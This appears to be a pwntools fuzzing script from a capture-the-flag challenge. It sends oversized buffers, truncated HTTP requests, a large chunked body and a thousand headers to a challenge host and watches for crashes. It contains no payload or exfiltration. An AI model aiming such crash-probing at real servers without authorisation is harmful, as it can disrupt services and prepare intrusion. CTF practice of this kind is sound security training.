#!/usr/bin/env python3
from pwn import *

context.log_level = 'error'

HOST = '58fbf0ab4786d7a6.chal.ctf.ae'
PORT = 443

def send_and_check(data, description):
    print(f"\n{description}:")
    try:
        io = remote(HOST, PORT, level='error')
        io.send(data)
        response = io.recvall(timeout=2)
        io.close()
        if response:
            print(f"  Response ({len(response)} bytes): {response[:100]}")
        else:
            print(f"  No response (possible crash)")
        return response
    except Exception as e:
        print(f"  Exception: {e}")
        return b""

# Test various malformed requests
send_and_check(b"A" * 100, "100 bytes no HTTP")
send_and_check(b"A" * 1000, "1000 bytes no HTTP")
send_and_check(b"A" * 10000, "10000 bytes no HTTP")

send_and_check(b"GET ", "Incomplete GET")
send_and_check(b"GET /", "GET without version")
send_and_check(b"GET / HTT", "Incomplete HTTP version")

send_and_check(b"GET / HTTP/1.1\r\n", "No headers, no end")
send_and_check(b"GET / HTTP/1.1\r\nHost: ", "Incomplete Host header")

# Try chunked encoding
chunked = b"POST / HTTP/1.1\r\nHost: test\r\nTransfer-Encoding: chunked\r\n\r\n"
chunked += b"1000\r\n" + b"A" * 0x1000 + b"\r\n0\r\n\r\n"
send_and_check(chunked, "Chunked with large chunk")

# Try with newlines in unexpected places
send_and_check(b"GET /\r\n\r\n" + b"A" * 1000, "Data after HTTP request")

# Try very long line
send_and_check(b"A" * 100000 + b"\r\n", "Very long single line")

# Try many headers
many_headers = b"GET / HTTP/1.1\r\n"
for i in range(1000):
    many_headers += f"X-Header-{i}: value\r\n".encode()
many_headers += b"\r\n"
send_and_check(many_headers, "1000 headers")
